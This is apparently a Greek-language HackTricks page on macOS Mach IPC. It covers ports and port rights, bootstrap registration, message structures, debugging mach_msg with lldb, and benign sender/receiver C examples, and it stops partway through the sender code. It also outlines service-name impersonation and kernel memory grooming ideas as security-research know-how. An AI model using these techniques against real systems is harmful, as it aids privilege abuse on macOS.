# <span class="translation-source-anchor" id="macos-ipc---inter-process-communication"></span>macOS IPC - Επικοινωνία μεταξύ διεργασιών

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="mach-messaging-via-ports"></span>Ανταλλαγή μηνυμάτων Mach μέσω θυρών

### <span class="translation-source-anchor" id="basic-information"></span>Βασικές πληροφορίες

Το Mach χρησιμοποιεί τις **εργασίες** ως τη **μικρότερη μονάδα** κοινής χρήσης πόρων και κάθε εργασία μπορεί να περιέχει **πολλαπλά νήματα**. Αυτές οι **εργασίες και τα νήματα αντιστοιχίζονται ένα προς ένα σε διεργασίες και νήματα POSIX**.

Η επικοινωνία μεταξύ εργασιών πραγματοποιείται μέσω της επικοινωνίας μεταξύ διεργασιών του Mach (IPC), με τη χρήση μονόδρομων διαύλων επικοινωνίας. **Τα μηνύματα μεταφέρονται μεταξύ θυρών**, οι οποίες λειτουργούν ως **ουρές μηνυμάτων** που διαχειρίζεται ο πυρήνας.

Μια **θύρα** είναι το **βασικό** στοιχείο του Mach IPC. Μπορεί να χρησιμοποιηθεί για την **αποστολή και τη λήψη μηνυμάτων**.

Κάθε διεργασία διαθέτει έναν **πίνακα IPC**, στον οποίο μπορεί κανείς να βρει τις **θύρες Mach της διεργασίας**. Το όνομα μιας θύρας Mach είναι στην πραγματικότητα ένας αριθμός (ένας δείκτης προς το αντικείμενο του πυρήνα).

Μια διεργασία μπορεί επίσης να στείλει το όνομα μιας θύρας μαζί με ορισμένα δικαιώματα **σε μια διαφορετική εργασία**, και ο πυρήνας θα φροντίσει να εμφανιστεί αυτή η καταχώριση στον **πίνακα IPC της άλλης εργασίας**.

### <span class="translation-source-anchor" id="port-rights"></span>Δικαιώματα θυρών

Τα δικαιώματα θυρών, που καθορίζουν ποιες ενέργειες μπορεί να εκτελέσει μια εργασία, είναι καθοριστικά για αυτή την επικοινωνία. Τα πιθανά **δικαιώματα θυρών** είναι ([ορισμοί από εδώ](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)):<sup>[[1]](#references)</sup>

- **Δικαίωμα λήψης**, που επιτρέπει τη λήψη μηνυμάτων τα οποία αποστέλλονται στη θύρα. Οι θύρες Mach είναι ουρές MPSC (πολλαπλοί παραγωγοί, ένας καταναλωτής), πράγμα που σημαίνει ότι μπορεί να υπάρχει μόνο **ένα δικαίωμα λήψης για κάθε θύρα** σε ολόκληρο το σύστημα (σε αντίθεση με τα pipes, όπου πολλές διεργασίες μπορούν να κατέχουν περιγραφείς αρχείων για το άκρο ανάγνωσης του ίδιου pipe).
  - Μια **εργασία με δικαίωμα Receive** μπορεί να λαμβάνει μηνύματα και να **δημιουργεί δικαιώματα Send**, που της επιτρέπουν να στέλνει μηνύματα. Αρχικά, μόνο η **ίδια η εργασία έχει δικαίωμα Receive στη δική της θύρα**.
  - Αν ο κάτοχος του δικαιώματος Receive **τερματιστεί** ή το καταργήσει, το **δικαίωμα Send καθίσταται άχρηστο (dead name).**
- **Δικαίωμα αποστολής**, που επιτρέπει την αποστολή μηνυμάτων στη θύρα.
  - Το δικαίωμα Send μπορεί να **κλωνοποιηθεί**, ώστε μια εργασία που το κατέχει να μπορεί να το κλωνοποιήσει και να **το παραχωρήσει σε τρίτη εργασία**.
  - Σημειώστε ότι τα **δικαιώματα θυρών** μπορούν επίσης να **μεταβιβαστούν** μέσω μηνυμάτων Mach.
- **Δικαίωμα αποστολής μίας φοράς**, που επιτρέπει την αποστολή ενός μηνύματος στη θύρα και στη συνέχεια παύει να υφίσταται.
  - Αυτό το δικαίωμα **δεν μπορεί** να **κλωνοποιηθεί**, αλλά μπορεί να **μεταφερθεί**.
- **Δικαίωμα συνόλου θυρών**, που αφορά ένα _σύνολο θυρών_ και όχι μία μεμονωμένη θύρα. Η εξαγωγή ενός μηνύματος από ένα σύνολο θυρών αφαιρεί ένα μήνυμα από μία από τις θύρες που περιέχει. Τα σύνολα θυρών μπορούν να χρησιμοποιηθούν για την ταυτόχρονη παρακολούθηση πολλών θυρών, όπως περίπου τα `select`/`poll`/`epoll`/`kqueue` στο Unix.
- **Dead name**, που δεν αποτελεί πραγματικό δικαίωμα θύρας, αλλά απλώς ένα στοιχείο κράτησης θέσης. Όταν μια θύρα καταστρέφεται, όλα τα υφιστάμενα δικαιώματα για αυτήν τη θύρα μετατρέπονται σε dead names.

**Οι εργασίες μπορούν να μεταβιβάζουν δικαιώματα SEND σε άλλες εργασίες**, επιτρέποντάς τους να στέλνουν μηνύματα ως απάντηση. **Τα δικαιώματα SEND μπορούν επίσης να κλωνοποιηθούν, ώστε μια εργασία να μπορεί να αντιγράψει το δικαίωμα και να το δώσει σε τρίτη εργασία**. Αυτό, σε συνδυασμό με μια ενδιάμεση διεργασία γνωστή ως **bootstrap server**, επιτρέπει την αποτελεσματική επικοινωνία μεταξύ εργασιών.

### File ports

Τα file ports επιτρέπουν την ενθυλάκωση περιγραφέων αρχείων σε θύρες Mach (με τη χρήση δικαιωμάτων θυρών Mach). Είναι δυνατό να δημιουργηθεί ένα `fileport` από έναν δεδομένο περιγραφέα αρχείου με το `fileport_makeport` και να δημιουργηθεί ένας περιγραφέας αρχείου από ένα `fileport` με το `fileport_makefd`.

### <span class="translation-source-anchor" id="establishing-a-communication"></span>Εγκαθίδρυση επικοινωνίας

Όπως αναφέρθηκε προηγουμένως, είναι δυνατή η αποστολή δικαιωμάτων μέσω μηνυμάτων Mach. Ωστόσο, **δεν μπορείτε να στείλετε ένα δικαίωμα χωρίς να διαθέτετε ήδη ένα δικαίωμα** για την αποστολή μηνύματος Mach. Πώς εγκαθιδρύεται, λοιπόν, η πρώτη επικοινωνία;

Σε αυτό συμμετέχει ο **bootstrap server** (**launchd** στο mac): καθώς **όλοι μπορούν να αποκτήσουν δικαίωμα SEND προς τον bootstrap server**, είναι δυνατό να του ζητήσουν δικαίωμα αποστολής μηνύματος σε άλλη διεργασία:

1. Η εργασία **A** δημιουργεί μια **νέα θύρα**, αποκτώντας το **δικαίωμα RECEIVE** σε αυτήν.
2. Η εργασία **A**, ως κάτοχος του δικαιώματος RECEIVE, **δημιουργεί ένα δικαίωμα SEND για τη θύρα**.
3. Η εργασία **A** εγκαθιδρύει **σύνδεση** με τον **bootstrap server** και **του στέλνει το δικαίωμα SEND** για τη θύρα που δημιούργησε αρχικά.
   - Θυμηθείτε ότι οποιοσδήποτε μπορεί να αποκτήσει δικαίωμα SEND προς τον bootstrap server.
4. Η εργασία A στέλνει ένα μήνυμα `bootstrap_register` στον bootstrap server για να **συσχετίσει τη συγκεκριμένη θύρα με ένα όνομα** όπως το `com.apple.taska`
5. Η εργασία **B** αλληλεπιδρά με τον **bootstrap server** για να εκτελέσει μια **αναζήτηση της υπηρεσίας** με βάση το όνομά της (`bootstrap_lookup`). Για να μπορέσει ο bootstrap server να απαντήσει, η εργασία B τού στέλνει, μέσα στο μήνυμα αναζήτησης, ένα **δικαίωμα SEND προς μια θύρα που είχε δημιουργήσει προηγουμένως**. Αν η αναζήτηση επιτύχει, ο **server αντιγράφει το δικαίωμα SEND** που έλαβε από την εργασία A και **το μεταβιβάζει στην εργασία B**.
   - Θυμηθείτε ότι οποιοσδήποτε μπορεί να αποκτήσει δικαίωμα SEND προς τον bootstrap server.
6. Με αυτό το δικαίωμα SEND, η **εργασία B** μπορεί να **στείλει** ένα **μήνυμα** **στην εργασία A**.
7. Για αμφίδρομη επικοινωνία, συνήθως η εργασία **B** δημιουργεί μια νέα θύρα με δικαίωμα **RECEIVE** και δικαίωμα **SEND**, και δίνει το **δικαίωμα SEND στην εργασία A**, ώστε αυτή να μπορεί να στέλνει μηνύματα στην εργασία B (αμφίδρομη επικοινωνία).

Ο bootstrap server **δεν μπορεί να επαληθεύσει** το όνομα υπηρεσίας που δηλώνει μια εργασία. Αυτό σημαίνει ότι μια **εργασία** θα μπορούσε δυνητικά να **υποδυθεί οποιαδήποτε εργασία του συστήματος**, για παράδειγμα **δηλώνοντας ψευδώς το όνομα μιας υπηρεσίας εξουσιοδότησης** και στη συνέχεια εγκρίνοντας κάθε αίτημα.

Γι' αυτό, η Apple αποθηκεύει τα **ονόματα των υπηρεσιών που παρέχονται από το σύστημα** σε ασφαλή αρχεία ρυθμίσεων, τα οποία βρίσκονται σε καταλόγους **προστατευμένους από το SIP**: `/System/Library/LaunchDaemons` και `/System/Library/LaunchAgents`. Μαζί με κάθε όνομα υπηρεσίας, **αποθηκεύεται και το αντίστοιχο εκτελέσιμο αρχείο**. Ο bootstrap server δημιουργεί και διατηρεί ένα **δικαίωμα RECEIVE για καθένα από αυτά τα ονόματα υπηρεσιών**.

Για αυτές τις προκαθορισμένες υπηρεσίες, η **διαδικασία αναζήτησης διαφέρει ελαφρώς**. Όταν πραγματοποιείται αναζήτηση ενός ονόματος υπηρεσίας, το launchd εκκινεί δυναμικά την υπηρεσία. Η νέα ροή εργασίας έχει ως εξής:

- Η εργασία **B** ξεκινά μια **αναζήτηση** μέσω του bootstrap για ένα όνομα υπηρεσίας.
- Το **launchd** ελέγχει αν η εργασία εκτελείται και, αν δεν εκτελείται, **την εκκινεί**.
- Η εργασία **A** (η υπηρεσία) εκτελεί ένα **bootstrap check-in** (`bootstrap_check_in()`). Εδώ, ο **bootstrap** server δημιουργεί ένα δικαίωμα SEND, το διατηρεί και **μεταβιβάζει το δικαίωμα RECEIVE στην εργασία A**.
- Το launchd αντιγράφει το **δικαίωμα SEND και το στέλνει στην εργασία B**.
- Η εργασία **B** δημιουργεί μια νέα θύρα με δικαίωμα **RECEIVE** και δικαίωμα **SEND**, και δίνει το **δικαίωμα SEND στην εργασία A** (την υπηρεσία), ώστε αυτή να μπορεί να στέλνει μηνύματα στην εργασία B (αμφίδρομη επικοινωνία).

Ωστόσο, αυτή η διαδικασία ισχύει μόνο για προκαθορισμένες εργασίες του συστήματος. Οι εργασίες που δεν ανήκουν στο σύστημα εξακολουθούν να λειτουργούν όπως περιγράφηκε αρχικά, κάτι που θα μπορούσε δυνητικά να επιτρέψει την πλαστοπροσωπία.

> [!CAUTION]
> Επομένως, το launchd δεν πρέπει ποτέ να καταρρεύσει, διαφορετικά θα καταρρεύσει ολόκληρο το σύστημα.

### <span class="translation-source-anchor" id="a-mach-message"></span>Ένα μήνυμα Mach

[Βρείτε περισσότερες πληροφορίες εδώ](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)<sup>[[4]](#references)</sup>

Η συνάρτηση `mach_msg`, που ουσιαστικά αποτελεί κλήση συστήματος, χρησιμοποιείται για την αποστολή και τη λήψη μηνυμάτων Mach. Η συνάρτηση απαιτεί το μήνυμα προς αποστολή ως πρώτο όρισμα. Αυτό το μήνυμα πρέπει να αρχίζει με μια δομή `mach_msg_header_t`, την οποία ακολουθεί το πραγματικό περιεχόμενο του μηνύματος. Η δομή ορίζεται ως εξής:

```c
typedef struct {
	mach_msg_bits_t               msgh_bits;
	mach_msg_size_t               msgh_size;
	mach_port_t                   msgh_remote_port;
	mach_port_t                   msgh_local_port;
	mach_port_name_t              msgh_voucher_port;
	mach_msg_id_t                 msgh_id;
} mach_msg_header_t;
```

Οι διεργασίες που διαθέτουν _**δικαίωμα λήψης**_ μπορούν να λαμβάνουν μηνύματα σε μια θύρα Mach. Αντίστοιχα, στους **αποστολείς** εκχωρείται _**δικαίωμα αποστολής**_ ή _**δικαίωμα αποστολής μίας χρήσης**_. Το δικαίωμα αποστολής μίας χρήσης επιτρέπει αποκλειστικά την αποστολή ενός μηνύματος, μετά την οποία παύει να ισχύει.<sup>[[11]](#references)</sup>

Το αρχικό πεδίο **`msgh_bits`** είναι μια μάσκα bit:

- Το πρώτο bit (το πιο σημαντικό) χρησιμοποιείται για να υποδείξει ότι ένα μήνυμα είναι σύνθετο (περισσότερα γι’ αυτό παρακάτω)
- Το 3ο και το 4ο χρησιμοποιούνται από τον πυρήνα
- Τα **5 λιγότερο σημαντικά bit του 2ου byte** μπορούν να χρησιμοποιηθούν για **voucher**: έναν άλλο τύπο θύρας για την αποστολή συνδυασμών κλειδιού/τιμής.
- Τα **5 λιγότερο σημαντικά bit του 3ου byte** μπορούν να χρησιμοποιηθούν για **τοπική θύρα**
- Τα **5 λιγότερο σημαντικά bit του 4ου byte** μπορούν να χρησιμοποιηθούν για **απομακρυσμένη θύρα**

Οι τύποι που μπορούν να οριστούν για τις θύρες voucher, την τοπική θύρα και την απομακρυσμένη θύρα είναι οι εξής (από το [**mach/message.h**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)):<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_TYPE_MOVE_RECEIVE      16      /* Must hold receive right */
#define MACH_MSG_TYPE_MOVE_SEND         17      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MOVE_SEND_ONCE    18      /* Must hold sendonce right */
#define MACH_MSG_TYPE_COPY_SEND         19      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MAKE_SEND         20      /* Must hold receive right */
#define MACH_MSG_TYPE_MAKE_SEND_ONCE    21      /* Must hold receive right */
#define MACH_MSG_TYPE_COPY_RECEIVE      22      /* NOT VALID */
#define MACH_MSG_TYPE_DISPOSE_RECEIVE   24      /* must hold receive right */
#define MACH_MSG_TYPE_DISPOSE_SEND      25      /* must hold send right(s) */
#define MACH_MSG_TYPE_DISPOSE_SEND_ONCE 26      /* must hold sendonce right */
```

Για παράδειγμα, το `MACH_MSG_TYPE_MAKE_SEND_ONCE` μπορεί να χρησιμοποιηθεί για να **υποδείξει** ότι πρέπει να παραχθεί και να μεταβιβαστεί ένα **δικαίωμα** **μίας μόνο αποστολής** για αυτή τη θύρα. Μπορεί επίσης να οριστεί το `MACH_PORT_NULL` ώστε ο παραλήπτης να μην μπορεί να απαντήσει.

Για να επιτευχθεί εύκολα **αμφίδρομη επικοινωνία**, μια διεργασία μπορεί να ορίσει μια **θύρα mach** στην **κεφαλίδα μηνύματος** mach, η οποία ονομάζεται _θύρα απάντησης_ (**`msgh_local_port`**). Εκεί ο **παραλήπτης** του μηνύματος μπορεί να **στείλει απάντηση** σε αυτό το μήνυμα.

> [!TIP]
> Σημειώστε ότι αυτό το είδος αμφίδρομης επικοινωνίας χρησιμοποιείται σε μηνύματα XPC που αναμένουν απάντηση (`xpc_connection_send_message_with_reply` και `xpc_connection_send_message_with_reply_sync`). Όμως **συνήθως δημιουργούνται διαφορετικές θύρες** για την αμφίδρομη επικοινωνία, όπως εξηγήθηκε προηγουμένως.

Τα άλλα πεδία της κεφαλίδας μηνύματος είναι:

- `msgh_size`: το μέγεθος ολόκληρου του πακέτου.
- `msgh_remote_port`: η θύρα στην οποία αποστέλλεται αυτό το μήνυμα.
- `msgh_voucher_port`: [mach vouchers](https://robert.sesek.com/2023/6/mach_vouchers.html).
- `msgh_id`: το ID αυτού του μηνύματος, το οποίο ερμηνεύεται από τον παραλήπτη.

> [!CAUTION]
> Σημειώστε ότι **τα μηνύματα mach αποστέλλονται μέσω μιας `mach port`**, η οποία είναι ένα **κανάλι επικοινωνίας με έναν μόνο παραλήπτη** και **πολλούς αποστολείς**, ενσωματωμένο στον πυρήνα mach. **Πολλές διεργασίες** μπορούν να **στείλουν μηνύματα** σε μια θύρα mach, αλλά κάθε δεδομένη στιγμή μόνο **μία διεργασία μπορεί να διαβάσει** από αυτήν.

Τα μηνύματα αποτελούνται από την **κεφαλίδα `mach_msg_header_t`**, ακολουθούμενη από το **σώμα** και το **trailer** (εάν υπάρχει), και μπορούν να παραχωρούν το δικαίωμα απάντησης σε αυτά. Σε αυτές τις περιπτώσεις, ο πυρήνας χρειάζεται απλώς να μεταφέρει το μήνυμα από τη μία εργασία στην άλλη.

Το **trailer** είναι **πληροφορίες που προστίθενται στο μήνυμα από τον πυρήνα** (δεν μπορούν να οριστούν από τον χρήστη) και μπορούν να ζητηθούν κατά τη λήψη του μηνύματος με τα flags `MACH_RCV_TRAILER_<trailer_opt>` (μπορούν να ζητηθούν διαφορετικές πληροφορίες).

#### <span class="translation-source-anchor" id="complex-messages"></span>Σύνθετα μηνύματα

Ωστόσο, υπάρχουν και άλλα, πιο **σύνθετα** μηνύματα, όπως εκείνα που μεταβιβάζουν πρόσθετα δικαιώματα θυρών ή μοιράζονται μνήμη, όπου ο πυρήνας πρέπει επίσης να στείλει αυτά τα αντικείμενα στον παραλήπτη. Σε αυτές τις περιπτώσεις, τίθεται το πιο σημαντικό bit του `msgh_bits` της κεφαλίδας.

Οι πιθανοί descriptors που μπορούν να μεταβιβαστούν ορίζονται στο [**`mach/message.h`**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html):<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_PORT_DESCRIPTOR                0
#define MACH_MSG_OOL_DESCRIPTOR                 1
#define MACH_MSG_OOL_PORTS_DESCRIPTOR           2
#define MACH_MSG_OOL_VOLATILE_DESCRIPTOR        3
#define MACH_MSG_GUARDED_PORT_DESCRIPTOR        4

#pragma pack(push, 4)

typedef struct{
	natural_t                     pad1;
	mach_msg_size_t               pad2;
	unsigned int                  pad3 : 24;
	mach_msg_descriptor_type_t    type : 8;
} mach_msg_type_descriptor_t;
```

Στα 32 bit, όλοι οι descriptors έχουν μέγεθος 12B και ο τύπος του descriptor βρίσκεται στο 11ο byte. Στα 64 bit, τα μεγέθη ποικίλλουν.

> [!CAUTION]
> Ο kernel αντιγράφει τους descriptors από ένα task σε άλλο, αλλά πρώτα **δημιουργεί ένα αντίγραφο στη μνήμη του kernel**. Αυτή η τεχνική, γνωστή ως «Feng Shui», έχει αξιοποιηθεί σε διάφορα exploits ώστε **ο kernel να αντιγράφει δεδομένα στη μνήμη του**, κάνοντας μια διεργασία να στέλνει descriptors στον εαυτό της. Στη συνέχεια, η διεργασία μπορεί να λάβει τα μηνύματα (ο kernel θα τα αποδεσμεύσει).
>
> Είναι επίσης δυνατό να **σταλούν port rights σε μια ευάλωτη διεργασία**, και τα port rights θα εμφανιστούν απλώς στη διεργασία (ακόμη κι αν αυτή δεν τα χειρίζεται).

### <span class="translation-source-anchor" id="mac-ports-apis"></span>APIs των Mac Ports

Σημειώστε ότι τα ports συνδέονται με τον χώρο ονομάτων του task, οπότε, για τη δημιουργία ή την αναζήτηση ενός port, γίνεται επίσης αναζήτηση στον χώρο ονομάτων του task (περισσότερα στο `mach/mach_port.h`):<sup>[[6]](#references)</sup>

- **`mach_port_allocate` | `mach_port_construct`**: **Δημιουργία** ενός port.
  - Το `mach_port_allocate` μπορεί επίσης να δημιουργήσει ένα **port set**: δικαίωμα λήψης για μια ομάδα ports. Κάθε φορά που λαμβάνεται ένα μήνυμα, υποδεικνύεται από ποιο port προήλθε.
- `mach_port_allocate_name`: Αλλαγή του ονόματος του port (από προεπιλογή, ακέραιος 32 bit)
- `mach_port_names`: Λήψη των ονομάτων των ports από έναν στόχο
- `mach_port_type`: Λήψη των δικαιωμάτων ενός task επί ενός ονόματος
- `mach_port_rename`: Μετονομασία ενός port (όπως το dup2 για τους FDs)
- `mach_port_allocate`: Εκχώρηση ενός νέου RECEIVE, PORT_SET ή DEAD_NAME
- `mach_port_insert_right`: Δημιουργία ενός νέου δικαιώματος σε ένα port για το οποίο έχετε RECEIVE
- `mach_port_...`
- **`mach_msg`** | **`mach_msg_overwrite`**: Συναρτήσεις που χρησιμοποιούνται για την **αποστολή και λήψη μηνυμάτων mach**. Η έκδοση overwrite επιτρέπει τον καθορισμό διαφορετικού buffer για τη λήψη μηνυμάτων (η άλλη έκδοση απλώς επαναχρησιμοποιεί το ίδιο).

### <span class="translation-source-anchor" id="debug-mach_msg"></span>Αποσφαλμάτωση του mach_msg

Καθώς οι συναρτήσεις **`mach_msg`** και **`mach_msg_overwrite`** χρησιμοποιούνται για την αποστολή και τη λήψη μηνυμάτων, η τοποθέτηση ενός breakpoint σε αυτές επιτρέπει την επιθεώρηση των μηνυμάτων που αποστέλλονται και λαμβάνονται.

Για παράδειγμα, ξεκινήστε την αποσφαλμάτωση οποιασδήποτε εφαρμογής μπορείτε να αποσφαλματώσετε, καθώς θα φορτώσει το **`libSystem.B` που θα χρησιμοποιήσει αυτή τη συνάρτηση**.

<pre class="language-armasm"><code class="lang-armasm"><strong>(lldb) b mach_msg
</strong>Breakpoint 1: where = libsystem_kernel.dylib`mach_msg, address = 0x00000001803f6c20
<strong>(lldb) r
</strong>Process 71019 launched: '/Users/carlospolop/Desktop/sandboxedapp/SandboxedShellAppDown.app/Contents/MacOS/SandboxedShellApp' (arm64)
Process 71019 stopped
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
    frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
libsystem_kernel.dylib`mach_msg:
->  0x181d3ac20 <+0>:  pacibsp
    0x181d3ac24 <+4>:  sub    sp, sp, #0x20
    0x181d3ac28 <+8>:  stp    x29, x30, [sp, #0x10]
    0x181d3ac2c <+12>: add    x29, sp, #0x10
Target 0: (SandboxedShellApp) stopped.
<strong>(lldb) bt
</strong>* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
    frame #1: 0x0000000181ac3454 libxpc.dylib`_xpc_pipe_mach_msg + 56
    frame #2: 0x0000000181ac2c8c libxpc.dylib`_xpc_pipe_routine + 388
    frame #3: 0x0000000181a9a710 libxpc.dylib`_xpc_interface_routine + 208
    frame #4: 0x0000000181abbe24 libxpc.dylib`_xpc_init_pid_domain + 348
    frame #5: 0x0000000181abb398 libxpc.dylib`_xpc_uncork_pid_domain_locked + 76
    frame #6: 0x0000000181abbbfc libxpc.dylib`_xpc_early_init + 92
    frame #7: 0x0000000181a9583c libxpc.dylib`_libxpc_initializer + 1104
    frame #8: 0x000000018e59e6ac libSystem.B.dylib`libSystem_initializer + 236
    frame #9: 0x0000000181a1d5c8 dyld`invocation function for block in dyld4::Loader::findAndRunAllInitializers(dyld4::RuntimeState&) const::$_0::operator()() const + 168
</code></pre>

Για να λάβετε τα ορίσματα της **`mach_msg`**, ελέγξτε τους καταχωρητές. Αυτά είναι τα ορίσματα (από το [mach/message.h](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)):

```c
__WATCHOS_PROHIBITED __TVOS_PROHIBITED
extern mach_msg_return_t        mach_msg(
	mach_msg_header_t *msg,
	mach_msg_option_t option,
	mach_msg_size_t send_size,
	mach_msg_size_t rcv_size,
	mach_port_name_t rcv_name,
	mach_msg_timeout_t timeout,
	mach_port_name_t notify);
```

Λάβετε τις τιμές από τα μητρώα:

```armasm
reg read $x0 $x1 $x2 $x3 $x4 $x5 $x6
      x0 = 0x0000000124e04ce8 ;mach_msg_header_t (*msg)
      x1 = 0x0000000003114207 ;mach_msg_option_t (option)
      x2 = 0x0000000000000388 ;mach_msg_size_t (send_size)
      x3 = 0x0000000000000388 ;mach_msg_size_t (rcv_size)
      x4 = 0x0000000000001f03 ;mach_port_name_t (rcv_name)
      x5 = 0x0000000000000000 ;mach_msg_timeout_t (timeout)
      x6 = 0x0000000000000000 ;mach_port_name_t (notify)
```

Επιθεωρήστε την κεφαλίδα του μηνύματος ελέγχοντας το πρώτο όρισμα:

```armasm
(lldb) x/6w $x0
0x124e04ce8: 0x00131513 0x00000388 0x00000807 0x00001f03
0x124e04cf8: 0x00000b07 0x40000322

; 0x00131513 -> mach_msg_bits_t (msgh_bits) = 0x13 (MACH_MSG_TYPE_COPY_SEND) in local | 0x1500 (MACH_MSG_TYPE_MAKE_SEND_ONCE) in remote | 0x130000 (MACH_MSG_TYPE_COPY_SEND) in voucher
; 0x00000388 -> mach_msg_size_t (msgh_size)
; 0x00000807 -> mach_port_t (msgh_remote_port)
; 0x00001f03 -> mach_port_t (msgh_local_port)
; 0x00000b07 -> mach_port_name_t (msgh_voucher_port)
; 0x40000322 -> mach_msg_id_t (msgh_id)
```

Αυτός ο τύπος `mach_msg_bits_t` είναι πολύ συνηθισμένος, καθώς επιτρέπει την αποστολή απάντησης.

### <span class="translation-source-anchor" id="enumerate-ports"></span>Απαρίθμηση θυρών

```bash
lsmp -p <pid>

sudo lsmp -p 1
Process (1) : launchd
  name      ipc-object    rights     flags   boost  reqs  recv  send sonce oref  qlimit  msgcount  context            identifier  type
---------   ----------  ----------  -------- -----  ---- ----- ----- ----- ----  ------  --------  ------------------ ----------- ------------
0x00000203  0x181c4e1d  send        --------        ---            2                                                  0x00000000  TASK-CONTROL SELF (1) launchd
0x00000303  0x183f1f8d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x00000403  0x183eb9dd  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000051b  0x1840cf3d  send        --------        ---            2        ->        6         0  0x0000000000000000 0x00011817  (380) WindowServer
0x00000603  0x183f698d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000070b  0x175915fd  recv,send   ---GS---     0  ---      1     2         Y        5         0  0x0000000000000000
0x00000803  0x1758794d  send        --------        ---            1                                                  0x00000000  CLOCK
0x0000091b  0x192c71fd  send        --------        D--            1        ->        1         0  0x0000000000000000 0x00028da7  (418) runningboardd
0x00000a6b  0x1d4a18cd  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00006a03  (92247) Dock
0x00000b03  0x175a5d4d  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00001803  (310) logd
[...]
0x000016a7  0x192c743d  recv,send   --TGSI--     0  ---      1     1         Y       16         0  0x0000000000000000
                  +     send        --------        ---            1         <-                                       0x00002d03  (81948) seserviced
                  +     send        --------        ---            1         <-                                       0x00002603  (74295) passd
                  [...]
```

Το **name** είναι το προεπιλεγμένο όνομα που δίνεται στη θύρα (δείτε πώς **αυξάνεται** στα πρώτα 3 bytes). Το **`ipc-object`** είναι το **συγκεχυμένο** μοναδικό **αναγνωριστικό** της θύρας.\
Προσέξτε επίσης πώς οι θύρες που έχουν μόνο δικαίωμα **`send`** **προσδιορίζουν τον κάτοχό** τους (όνομα θύρας + pid).\
Προσέξτε ακόμη τη χρήση του **`+`** για την ένδειξη **άλλων tasks που είναι συνδεδεμένα στην ίδια θύρα**.

Είναι επίσης δυνατό να χρησιμοποιήσετε το [**procesxp**](https://www.newosxbook.com/tools/procexp.html) για να δείτε και τα **ονόματα των καταχωρισμένων υπηρεσιών** (με το SIP απενεργοποιημένο, λόγω της ανάγκης για `com.apple.system-task-port`):

```
procesp 1 ports
```

Μπορείτε να εγκαταστήσετε αυτό το εργαλείο στο iOS κατεβάζοντάς το από το [http://newosxbook.com/tools/binpack64-256.tar.gz](http://newosxbook.com/tools/binpack64-256.tar.gz)

### <span class="translation-source-anchor" id="code-example"></span>Παράδειγμα κώδικα

Παρατηρήστε πώς ο **αποστολέας** **δεσμεύει** μια θύρα, δημιουργεί ένα **δικαίωμα αποστολής** για το όνομα `org.darlinghq.example` και το στέλνει στον **διακομιστή bootstrap**, ενώ ο αποστολέας ζήτησε το **δικαίωμα αποστολής** για αυτό το όνομα και το χρησιμοποίησε για να **στείλει ένα μήνυμα**.<sup>[[1]](#references)</sup>

{{#tabs}}
{{#tab name="receiver.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc receiver.c -o receiver

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Create a new port.
    mach_port_t port;
    kern_return_t kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &port);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_allocate() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_allocate() created port right name %d\n", port);


    // Give us a send right to this port, in addition to the receive right.
    kr = mach_port_insert_right(mach_task_self(), port, port, MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_insert_right() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_insert_right() inserted a send right\n");


    // Send the send right to the bootstrap server, so that it can be looked up by other processes.
    kr = bootstrap_register(bootstrap_port, "org.darlinghq.example", port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_register() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_register()'ed our port\n");


    // Wait for a message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
        mach_msg_trailer_t trailer;
    } message;

    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_RCV_MSG,     // Options. We're receiving a message.
        0,                // Size of the message being sent, if sending.
        sizeof(message),  // Size of the buffer for receiving.
        port,             // The port to receive a message on.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Got a message\n");

    message.some_text[9] = 0;
    printf("Text: %s, number: %d\n", message.some_text, message.some_number);
}
```

{{#endtab}}

{{#tab name="sender.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc sender.c -o sender

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Lookup the receiver port using the bootstrap server.
    mach_port_t port;
    kern_return_t kr = bootstrap_look_up(bootstrap_port, "org.darlinghq.example", &port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_look_up() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_look_up() returned port right name %d\n", port);


    // Construct our message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
    } message;

    message.header.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
    message.header.msgh_remote_port = port;
